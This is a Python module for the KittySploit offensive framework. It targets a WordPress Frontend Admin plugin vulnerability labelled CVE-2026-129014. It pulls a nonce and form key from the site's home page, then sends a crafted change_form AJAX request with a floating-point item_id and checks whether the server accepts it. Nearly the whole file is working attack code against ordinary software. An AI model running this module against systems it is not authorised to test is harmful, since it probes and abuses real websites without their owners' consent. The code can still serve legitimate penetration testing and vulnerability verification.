#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-129014 — Frontend Admin arbitrary object change_form AJAX."""

from __future__ import annotations

import re
from urllib.parse import quote

from kittysploit import *
from lib.protocols.http.http_client import Http_client


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "Frontend Admin CVE-2026-129014 change_form probe",
        "description": (
            "POST frontend_admin/forms/change_form with type=post&item_id=0.0."
        ),
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-129014"],
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-129014"],
        "tags": ["wordpress", "cve-2026-129014", "auxiliary"],
        "agent": {
            "approval_required": True,
            "produces": ["risk_signals"],
            "chain": {
                "suggested_followups": [
                    "scanner/http/wp_frontend_admin_cve_2026_129014_detect",
                ],
            },
        },
    }

    def run(self):
        home = self.http_request("GET", "/", allow_redirects=True)
        if not home:
            return False
        body = home.text or ""
        nonce_m = re.search(r'"nonce":"([a-f0-9]{10})","acf_version"', body)
        form_m = re.search(r'data-id="(form_[a-z0-9]+)"', body)
        if not nonce_m or not form_m:
            print_error("Nonce or form key missing")
            return False
        nonce, formkey = nonce_m.group(1), form_m.group(1)
        data = (
            f"action=frontend_admin/forms/change_form&nonce={nonce}"
            f"&form_data={quote(formkey)}&type=post&item_id=0.0"
            "&field_key=&step="
        )
        r = self.http_request(
            "POST",
            "/wp-admin/admin-ajax.php",
            headers={"Content-Type": "application/x-www-form-urlencoded"},
            data=data,
            allow_redirects=False,
        )
        if not r or int(r.status_code or 0) != 200:
            print_error("change_form failed")
            return False
        resp = r.text or ""
        ct = str(r.headers.get("Content-Type", "")).lower()
        if "json" not in ct:
            print_error("Not JSON")
            return False
        if '{"success":true,"data":{"reload_form":"' not in resp:
            print_error("Success reload_form not returned")
            return False
        print_success("Frontend Admin change_form accepted floating item_id")
        self.set_info(severity="high", cve="CVE-2026-129014", form=formkey)
        return True